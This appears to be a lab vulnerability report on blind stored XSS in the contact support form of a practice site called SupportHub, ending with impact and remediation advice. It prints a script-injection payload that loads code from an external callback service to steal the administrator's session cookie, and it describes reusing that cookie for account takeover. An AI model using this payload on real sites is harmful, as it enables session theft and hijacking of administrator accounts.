## Blind XSS - SupportHub Customer Support

## Description
**Affected URL:** `http://supporthub.pwnedbox.site/`

A blind stored Cross-Site Scripting (XSS) vulnerability exists in the "Contact Support" feature of the application. User input submitted through the contact support fields is stored server-side without sanitization and rendered back unencoded when an administrator views the submitted ticket in the admin panel. Because the attacker cannot directly observe the execution (it only fires in a privileged user's browser), an out-of-band XSS callback service was used to confirm execution, and the captured session cookie demonstrates full account takeover.

This is a security issue because the injected script is persisted in the support ticket data and executes in the administrator's browser context, with the administrator's session privileges, when the ticket is viewed, without the attacker needing visibility into the admin panel.

## Steps to Reproduce
1. Open `http://supporthub.pwnedbox.site/` and navigate to the "Contact Support" option.
2. Enter the payload `'"><script src=https://xss.report/c/navi></script>` into all possible fields of the contact support form and submit.
3. Log in to the lab's admin interface.
4. Open the submitted ticket and inspect the page source code.
5. Observe that the stored payload executes in the administrator's browser, loading the external script from the XSS callback domain.
6. Check the XSS callback dashboard (xss.report) and confirm that a callback was captured, including the administrator's session cookie.
7. Use the captured session cookie to authenticate as the administrator, confirming full account takeover.

## POC

Step 1: Submit the contact support form with payload `'"><script src=https://xss.report/c/navi></script>` in all available fields.

<img width="716" height="533" alt="image" src="https://github.com/user-attachments/assets/3c3ea9bc-ac39-4192-8e31-bc3c60a132fa" />

Step 2: Log in to the admin panel, open the submitted ticket, and inspect the source code.

<img width="719" height="517" alt="image" src="https://github.com/user-attachments/assets/97c42b25-3d62-46f6-a8ac-90a36a0958fa" />

Step 3: Check the XSS callback dashboard for the captured request and session cookie.

<img width="719" height="338" alt="image" src="https://github.com/user-attachments/assets/acfd5f99-f9ff-42fb-9cd5-d50ccca8db19" />

<img width="959" height="497" alt="image" src="https://github.com/user-attachments/assets/d21ab72c-0541-48fb-b301-4a867697476e" />

Use the captured cookie to access the admin account.

**Result:** The unsanitized payload is stored server-side and executes when viewed by the administrator, loading the external script, capturing the admin's session cookie, and allowing full admin account takeover using that cookie, confirming blind stored XSS.

## Impact
1. Attacker-controlled script executes in the administrator's browser session.
2. Admin session cookie is captured, enabling full account takeover.
3. Attacker gains complete control of the administrator's account and privileges.
4. Attacker gains visibility into privileged admin panel content/actions via the callback.
5. The attacker can pivot to further attacks using the compromised admin session.

## Remediation
1. Apply output encoding to all contact support fields wherever they are rendered, especially in the admin panel.
2. Sanitize and validate input server-side before storing it, rejecting HTML/script content.
3. Set `HttpOnly`, `Secure`, and `SameSite` flags on session cookies to prevent cookie theft via XSS.
4. Enforce a strict CSP to block loading of external scripts and inline script execution.
5. Treat all user-submitted content as untrusted, including in internal/admin-only views.
